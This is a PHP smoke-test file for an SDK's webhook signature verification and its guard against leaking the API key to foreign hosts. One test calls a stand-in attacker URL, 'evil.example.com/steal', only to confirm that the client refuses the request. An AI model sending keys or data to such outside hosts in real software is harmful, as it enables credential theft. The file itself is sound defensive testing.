<?php

declare(strict_types=1);

require __DIR__ . '/../src/ApiException.php';
require __DIR__ . '/../src/Client.php';

use LoginWA\SDK\ApiException;
use LoginWA\SDK\Client;

function assertTrue(bool $cond, string $msg): void
{
    if (! $cond) {
        fwrite(STDERR, "FAIL: {$msg}\n");
        exit(1);
    }
}

$secret = 'whsec_test_secret';
$rawBody = '{"event":"message.incoming","data":{"from":"6281234567890","message":"hi"}}';
$hex = hash_hmac('sha256', $rawBody, $secret);

assertTrue(Client::verifyWebhookSignature($rawBody, $hex, $secret), 'raw hex signature must verify');
assertTrue(Client::verifyWebhookSignature($rawBody, strtoupper($hex), $secret), 'uppercase hex must verify');
assertTrue(Client::verifyWebhookSignature($rawBody, 'sha256=' . $hex, $secret), 'sha256= prefix must verify');
assertTrue(Client::verifyWebhookSignature($rawBody, 'SHA256=' . $hex, $secret), 'SHA256= prefix must verify');
assertTrue(! Client::verifyWebhookSignature($rawBody, str_repeat('0', 64), $secret), 'wrong digest must fail');
assertTrue(! Client::verifyWebhookSignature('{"tampered":true}', $hex, $secret), 'tampered body must fail');
assertTrue(! Client::verifyWebhookSignature($rawBody, null, $secret), 'null header must fail');
assertTrue(! Client::verifyWebhookSignature($rawBody, '', $secret), 'empty header must fail');
assertTrue(! Client::verifyWebhookSignature($rawBody, $hex, ''), 'empty secret must fail');
assertTrue(! Client::verifyWebhookSignature($rawBody, 'not-hex!', $secret), 'non-hex header must fail');

$client = new Client('sec_test_key');
$threw = false;
try {
    $client->post('https://evil.example.com/steal', ['hello' => 'world']);
} catch (ApiException $e) {
    $threw = str_contains($e->getMessage(), 'Refusing to send the API key');
}
assertTrue($threw, 'off-host absolute URL must throw ApiException');

echo "PHP SDK smoke tests passed (11 assertions)\n";
